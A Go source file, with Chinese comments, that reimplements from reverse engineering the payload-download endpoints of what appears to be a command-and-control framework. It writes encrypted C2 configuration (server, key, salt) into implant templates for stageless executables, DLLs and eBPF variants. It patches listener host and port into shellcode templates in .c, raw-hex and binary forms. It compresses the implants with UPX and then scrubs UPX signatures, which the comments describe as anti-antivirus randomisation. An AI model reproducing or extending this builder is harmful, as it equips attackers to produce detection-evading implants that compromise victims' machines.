package server

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/md5"
	"crypto/rand"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
)

// 本文件还原 DownloadController 的 Stageless / Dll / Listen / ListenDll 四个下载接口。
//
// 依据（与原版 130 运行中服务逐字节对照 + Kuna 伪代码 stageless.json/dll.json/listen.json）：
//   - 模板（静态/embed_fs 切自原 binary embed.FS）里有一段 20480 字节的 0x19 填充区
//     （stageless/* 44 个、dll/* 10 个全部含且各只有一处）。
//   - 该区域被替换为 20480 字节配置块：
//       前 16 字节 = MD5(vkey) 原始字节（AES-128 key，同时作 CBC IV）
//       其余 20464 字节 = AES-128-CBC( JSON 明文右侧补 \0 到 20464 字节 )
//     JSON 字段顺序固定：server,type,vkey,proxy,salt,l,e,d,h。
//   - upx=true 时用内嵌 bin/upx_linux_amd64 做 UPX 压缩（默认档），再做特征擦除：
//       全部 "UPX!" → 随机 3 个可打印字符 + "!"；"$Info: ... $" 与 "$Id: ... $" 的正文
//       替换为等长随机可打印串(0x21..0x7e)。
//     （原文实为反 AV 随机化，因此 upx=true 的输出除随机区外应逐字节一致。）
//   - 响应头：Content-Disposition/Content-Type/Content-Transfer-Encoding/Cache-Control/
//       Content-Description/Expires/Pragma，filename 为模板 basename（{mode}_{arch}）。
//
// 对 130 原版实测确认（见 README §38）：
//   - Stageless 的 server/proxy 取值：dns/doh/dot → server=PublicDNS、proxy(JSON)=DNSDomain；
//     oss → 需 vip（否则 "Not VIP License"）、server=OssUrl、proxy=查询参数；
//     其余(tcp/ws/kcp) → server=ConnectAddr、proxy=查询参数。
//   - Listen 的 server=host:port；JSON l 恒为 true（与 listen 查询参数无关）、e=ebpf。
//   - Stageless/Dll 的 d/h 来自 Listener 的 DisconnectTimeout/PingInterval；Listen/ListenDll 固定 30/10。

const configRegionSize = 0x5000 // 20480

// payloadConfig 是写入载荷的明文 JSON，字段顺序即结构体顺序（与原版一致）。
type payloadConfig struct {
	Server string `json:"server"`
	Type   string `json:"type"`
	Vkey   string `json:"vkey"`
	Proxy  string `json:"proxy"`
	Salt   string `json:"salt"`
	L      bool   `json:"l"`
	E      bool   `json:"e"`
	D      int    `json:"d"`
	H      int    `json:"h"`
}

// buildConfigBlob 生成 20480 字节配置块：MD5(vkey) + AES-128-CBC(零补齐 JSON)。
func buildConfigBlob(cfg payloadConfig) ([]byte, error) {
	js, err := json.Marshal(cfg)
	if err != nil {
		return nil, err
	}
	if len(js) > configRegionSize-16 {
		return nil, errors.New("config too large")
	}
	plain := make([]byte, configRegionSize-16)
	copy(plain, js)
	key := md5.Sum([]byte(cfg.Vkey))
	blk, err := aes.NewCipher(key[:])
	if err != nil {
		return nil, err
	}
	out := make([]byte, configRegionSize)
	copy(out, key[:])
	cipher.NewCBCEncrypter(blk, key[:]).CryptBlocks(out[16:], plain)
	return out, nil
}

// fillConfigRegion 把模板里 20480 字节的 0x19 填充区替换为配置块。
func fillConfigRegion(tmpl []byte, cfg payloadConfig) ([]byte, error) {
	region := make([]byte, configRegionSize)
	for i := range region {
		region[i] = 0x19
	}
	idx := indexBytes(tmpl, region)
	if idx < 0 {
		return nil, errors.New("config region not found")
	}
	blob, err := buildConfigBlob(cfg)
	if err != nil {
		return nil, err
	}
	out := make([]byte, len(tmpl))
	copy(out, tmpl)
	copy(out[idx:], blob)
	return out, nil
}

// upxPackAndMangle 用内嵌的 upx_linux_amd64 压缩，并擦除 UPX 特征。
// 原版 v_linux_amd64 同样只在 Linux 上执行内嵌 upx；其它平台返回未压缩数据并记日志。
func upxPackAndMangle(data []byte) ([]byte, error) {
	if runtime.GOOS != "linux" {
		return data, nil
	}
	upxBin, err := assetRead("bin/upx_linux_amd64")
	if err != nil {
		return data, err
	}
	dir, err := os.MkdirTemp("", "vs-upx-*")
	if err != nil {
		return data, err
	}
	defer os.RemoveAll(dir)
	upxPath := filepath.Join(dir, "upx")
	inPath := filepath.Join(dir, "in")
	outPath := filepath.Join(dir, "out")
	if err := os.WriteFile(upxPath, upxBin, 0o700); err != nil {
		return data, err
	}
	if err := os.WriteFile(inPath, data, 0o700); err != nil {
		return data, err
	}
	cmd := exec.Command(upxPath, "-o", outPath, inPath)
	cmd.Stdout, cmd.Stderr = io.Discard, io.Discard
	if err := cmd.Run(); err != nil {
		// 压缩失败时保持原样（推断：原版此处失败会回退原始载荷，未能在原版上触发）。
		return data, nil
	}
	packed, err := os.ReadFile(outPath)
	if err != nil {
		return data, nil
	}
	return mangleUPX(packed), nil
}

// mangleUPX removes UPX fingerprints the same way the original does (verified against 130):
//   - PE stamp "4.22\x00UPX!" (9 bytes) -> 9 random printable chars
//   - all remaining "UPX!" -> 3 random printable chars + "!" (one shared prefix per download)
//   - PE section names "UPX0"/"UPX1"/"UPX2" -> 4 independent random printable chars each
//   - banner bodies of "$Info: ... $" and "$Id: ... $" -> random printable of the same length
func mangleUPX(b []byte) []byte {
	out := replaceAllBytes(b, []byte("4.22\x00UPX!"), randPrintable(9))
	magic := append(randPrintable(3), '!')
	out = replaceAllBytes(out, []byte("UPX!"), magic)
	for _, name := range []string{"UPX0", "UPX1", "UPX2"} {
		out = replaceAllBytes(out, []byte(name), randPrintable(4))
	}
	out = randomizeUPXBanner(out, "$Info: ")
	out = randomizeUPXBanner(out, "$Id: ")
	return out
}

// randPrintable returns n random printable ASCII bytes (0x21..0x7e).
func randPrintable(n int) []byte {
	const lo, hi = 0x21, 0x7e
	span := hi - lo + 1
	buf := make([]byte, n)
	rand.Read(buf)
	for i := range buf {
		buf[i] = byte(lo + int(buf[i])%span)
	}
	return buf
}

// randomizeUPXBanner 在 out 中定位 "<prefix><正文> $\n"，把正文替换成等长随机可打印 ASCII(0x21..0x7e)。
func randomizeUPXBanner(out []byte, prefix string) []byte {
	pre := []byte(prefix)
	i := indexBytes(out, pre)
	if i < 0 {
		return out
	}
	start := i + len(pre)
	// 结束标记是 " $"（后跟 \n\0）
	end := -1
	for j := start; j+2 < len(out); j++ {
		if out[j] == ' ' && out[j+1] == '$' && (out[j+2] == '\n' || out[j+2] == 0) {
			end = j
			break
		}
	}
	if end < 0 || end <= start {
		return out
	}
	const lo, hi = 0x21, 0x7e
	span := hi - lo + 1
	buf := make([]byte, end-start)
	rand.Read(buf) // crypto/rand；失败也只会留下零值，长度不变
	for k := range buf {
		buf[k] = byte(lo + int(buf[k])%span)
	}
	copy(out[start:end], buf)
	return out
}

// listenerConnectHostPort 取 Listener.ConnectAddr 的 host/port。
// 原版 Stage：tcp→net.SplitHostPort(ConnectAddr)；ws→url.Parse(ConnectAddr) 后取 Host 再 SplitHostPort。
// 失败时返回非空错误文案：url/SplitHostPort 失败 → "host format error"；
// 端口非数字 → "port format error"（推断，未在原版上触发过）；host > 32 由调用方单独检查 "host too long"。
func listenerConnectHostPort(l *Listener) (string, int, string) {
	target := l.ConnectAddr
	if l.Mode == "ws" {
		u, err := url.Parse(target)
		if err != nil || u.Host == "" {
			return "", 0, "host format error"
		}
		target = u.Host
	}
	h, p, err := net.SplitHostPort(target)
	if err != nil {
		return "", 0, "host format error"
	}
	pv, err := strconv.Atoi(p)
	if err != nil || pv < 0 || pv > 65535 {
		return "", 0, "port format error"
	}
	return h, pv, ""
}

// writeDownload 发送带原版全部响应头的载荷。
func writeDownload(c *Ctx, filename string, data []byte) {
	setDownloadHeaders(c.W, filename)
	c.W.Header().Set("Content-Length", strconv.Itoa(len(data)))
	_, _ = c.W.Write(data)
}

// stagelessModeFields 返回 Stageless/Dll 写进配置的 server/proxy（按 Mode 分支）。
// 需要 vip 的模式（oss）不满足时返回 "Not VIP License"。
func stagelessModeFields(l *Listener, qProxy string) (server, cfgProxy, errMsg string) {
	switch l.Mode {
	case "dns", "doh", "dot":
		return l.PublicDNS, l.DNSDomain, ""
	case "oss":
		if !appCfg.VIP {
			return "", "", "Not VIP License"
		}
		return l.OssUrl, qProxy, ""
	default:
		return l.ConnectAddr, qProxy, ""
	}
}

// DownloadController.Stageless（0x1824740）
func handleDownloadStageless(c *Ctx) error {
	id := c.QInt("id")
	if id == 0 {
		c.Err("id is null")
		return nil
	}
	appStore.mu.RLock()
	l, ok := appStore.Listeners[id]
	appStore.mu.RUnlock()
	if !ok {
		c.Err("not found")
		return nil
	}
	arch := c.QStr("arch")
	server, cfgProxy, errMsg := stagelessModeFields(l, c.QStr("proxy"))
	if errMsg != "" {
		c.Err(errMsg)
		return nil
	}
	cfg := payloadConfig{
		Server: server,
		Type:   l.Mode,
		Vkey:   l.Vkey,
		Proxy:  cfgProxy,
		Salt:   l.EncryptSalt,
		L:      false,
		E:      false,
		D:      l.DisconnectTimeout,
		H:      l.PingInterval,
	}
	tmplMode := l.Mode
	if tmplMode == "doh" || tmplMode == "dot" {
		tmplMode = "dns"
	}
	name := "stageless/" + tmplMode + "_" + arch
	tmpl, err := assetRead(name)
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	out, err := fillConfigRegion(tmpl, cfg)
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	if c.QBool("upx") {
		out, err = upxPackAndMangle(out)
		if err != nil {
			c.Err(err.Error())
			return nil
		}
	}
	filename := filepath.Base(name)
	writeDownload(c, filename, out)
	return nil
}

// DownloadController.Dll（0x1829400）：arch=loader 时返回 script/dllLoader.go。
func handleDownloadDll(c *Ctx) error {
	arch := c.QStr("arch")
	if arch == "loader" {
		tmpl, err := assetRead("script/dllLoader.go")
		if err != nil {
			c.Err(err.Error())
			return nil
		}
		writeDownload(c, "dllLoader.go", tmpl)
		return nil
	}
	id := c.QInt("id")
	if id == 0 {
		c.Err("id is null")
		return nil
	}
	appStore.mu.RLock()
	l, ok := appStore.Listeners[id]
	appStore.mu.RUnlock()
	if !ok {
		c.Err("not found")
		return nil
	}
	server, cfgProxy, errMsg := stagelessModeFields(l, c.QStr("proxy"))
	if errMsg != "" {
		c.Err(errMsg)
		return nil
	}
	cfg := payloadConfig{
		Server: server,
		Type:   l.Mode,
		Vkey:   l.Vkey,
		Proxy:  cfgProxy,
		Salt:   l.EncryptSalt,
		L:      false,
		E:      false,
		D:      l.DisconnectTimeout,
		H:      l.PingInterval,
	}
	tmplMode := l.Mode
	if tmplMode == "doh" || tmplMode == "dot" {
		tmplMode = "dns"
	}
	name := "dll/" + tmplMode + "_" + arch
	tmpl, err := assetRead(name)
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	out, err := fillConfigRegion(tmpl, cfg)
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	if c.QBool("upx") {
		out, err = upxPackAndMangle(out)
		if err != nil {
			c.Err(err.Error())
			return nil
		}
	}
	writeDownload(c, filepath.Base(name), out)
	return nil
}

// listenPayload 是 Listen / ListenDll 共用逻辑：
//   - arch=loader → script/dllLoader.go
//   - 模板：ebpf? stageless/ebpf_{tp}_{arch} : stageless/{tp}_{arch}；ListenDll 为 dll/{tp}_{arch}
//   - server=host:port；l=true；e=ebpf(Listen)/false(ListenDll)；d=30/h=10。
func listenPayload(c *Ctx, isDll bool) error {
	arch := c.QStr("arch")
	if isDll && arch == "loader" {
		tmpl, err := assetRead("script/dllLoader.go")
		if err != nil {
			c.Err(err.Error())
			return nil
		}
		writeDownload(c, "dllLoader.go", tmpl)
		return nil
	}
	tp := c.QStr("tp")
	host := c.QStr("host")
	port := c.QInt("port")
	ebpf := c.QBool("ebpf")
	name := ""
	if isDll {
		name = "dll/" + tp + "_" + arch
	} else if ebpf {
		name = "stageless/ebpf_" + tp + "_" + arch
	} else {
		name = "stageless/" + tp + "_" + arch
	}
	cfg := payloadConfig{
		Server: host + ":" + strconv.Itoa(port),
		Type:   tp,
		Vkey:   c.QStr("vkey"),
		Proxy:  "",
		Salt:   c.QStr("salt"),
		L:      true,
		E:      ebpf && !isDll,
		D:      30,
		H:      10,
	}
	tmpl, err := assetRead(name)
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	out, err := fillConfigRegion(tmpl, cfg)
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	if c.QBool("upx") {
		out, err = upxPackAndMangle(out)
		if err != nil {
			c.Err(err.Error())
			return nil
		}
	}
	// 原版 Content-Disposition filename 固定为 {tp}_{arch}（ebpf 模板也不带 ebpf_ 前缀；
	// 130 实测：ebpf 模板的 Listen 返回 attachment; filename=tcp_linux_amd64）。
	writeDownload(c, tp+"_"+arch, out)
	return nil
}

// DownloadController.Listen（0x18259a0）
func handleDownloadListen(c *Ctx) error { return listenPayload(c, false) }

// DownloadController.ListenDll（0x182a5c0）
func handleDownloadListenDll(c *Ctx) error { return listenPayload(c, true) }

// ---------- Shellcode ----------

// DownloadController.Shellcode（0x1826b80）
//
// 模板 shellcode/{mode}_{arch}；arch 形如 windows_amd64.bin / .c / .raw.txt（前端选项）。
// 按后缀决定占位与填充的表示形态；替换是对整份模板做全局 ReplaceAll（与原版 130 实测一致，
// 连 .exe 里偶然出现的字节序列也会被替换——原版就这么干）：
//
//	.c       : 占位 "\x01\x01\x01\x01" … "\x09…" "\x03…" … "\x08…"，端口 "\xd9\x03"
//	           填充为每个 host 字节的 "\xHH"（小写）与端口 2 字节大端的 "\xHH\xHH"
//	.raw.txt : 占位 "01010101" … "08080808"（连续十六进制文本），端口 "d903"
//	           填充为 host 字节的小写 hex 文本与端口大端 hex 文本
//	其它(.bin/.exe): 占位为 01 01 01 01 / 09 09 09 09 / 03… / 04… / 05… / 06… / 07… / 08… 原始字节，
//	           端口 d9 03；填充为 32 字节 host 原始字节与端口 2 字节大端
//
// host 取 ConnectAddr（同 Stage；tcp→SplitHostPort、ws→url.Parse 后取 Host）；
// host > 32 → "host too long"（130 实测；注意区别于格式错误的 "host format error"）。
// 其余：id=0 → "id is null"；listener 不存在 → "not found"；非 tcp/ws → "Stage support TCP/WS only"；
// 模板缺失透传 "open <name>: file does not exist"。shellcode 模板不填配置区（.exe 的 0x19 区原样保留）。
func handleDownloadShellcode(c *Ctx) error {
	id := c.QInt("id")
	if id == 0 {
		c.Err("id is null")
		return nil
	}
	appStore.mu.RLock()
	l, ok := appStore.Listeners[id]
	appStore.mu.RUnlock()
	if !ok {
		c.Err("not found")
		return nil
	}
	if l.Mode != "tcp" && l.Mode != "ws" {
		c.Err("Stage support TCP/WS only")
		return nil
	}
	host, port, errMsg := listenerConnectHostPort(l)
	if errMsg != "" {
		c.Err(errMsg)
		return nil
	}
	h32, ok := padHost32(host)
	if !ok {
		c.Err("host too long")
		return nil
	}
	arch := c.QStr("arch")
	name := "shellcode/" + l.Mode + "_" + arch
	tmpl, err := assetRead(name)
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	var be [2]byte
	binary.BigEndian.PutUint16(be[:], uint16(port))

	var out []byte
	switch {
	case strings.HasSuffix(arch, ".c"):
		// \x01\x01\x01\x01 形式的转义文本
		out = tmpl
		for i, p := range stagePlaceholders {
			oldPat := make([]byte, 0, 16)
			for _, v := range p {
				oldPat = append(oldPat, []byte(fmt.Sprintf("\\x%02x", v))...)
			}
			newPat := make([]byte, 0, 16)
			for _, v := range h32[i*4 : i*4+4] {
				newPat = append(newPat, []byte(fmt.Sprintf("\\x%02x", v))...)
			}
			out = replaceAllBytes(out, oldPat, newPat)
		}
		out = replaceAllBytes(out,
			[]byte(fmt.Sprintf("\\x%02x\\x%02x", stagePortPlaceholder[0], stagePortPlaceholder[1])),
			[]byte(fmt.Sprintf("\\x%02x\\x%02x", be[0], be[1])))
	case strings.HasSuffix(arch, ".raw.txt"):
		// 01010101 形式的十六进制文本
		out = tmpl
		for i, p := range stagePlaceholders {
			oldPat := []byte(fmt.Sprintf("%02x%02x%02x%02x", p[0], p[1], p[2], p[3]))
			newPat := []byte(fmt.Sprintf("%02x%02x%02x%02x",
				h32[i*4], h32[i*4+1], h32[i*4+2], h32[i*4+3]))
			out = replaceAllBytes(out, oldPat, newPat)
		}
		out = replaceAllBytes(out, []byte("d903"), []byte(fmt.Sprintf("%02x%02x", be[0], be[1])))
	default:
		// 原始字节占位
		out = tmpl
		for i := range stagePlaceholders {
			out = replaceAllBytes(out, stagePlaceholders[i], h32[i*4:i*4+4])
		}
		out = replaceAllBytes(out, stagePortPlaceholder, be[:])
	}
	writeDownload(c, filepath.Base(name), out)
	return nil
}
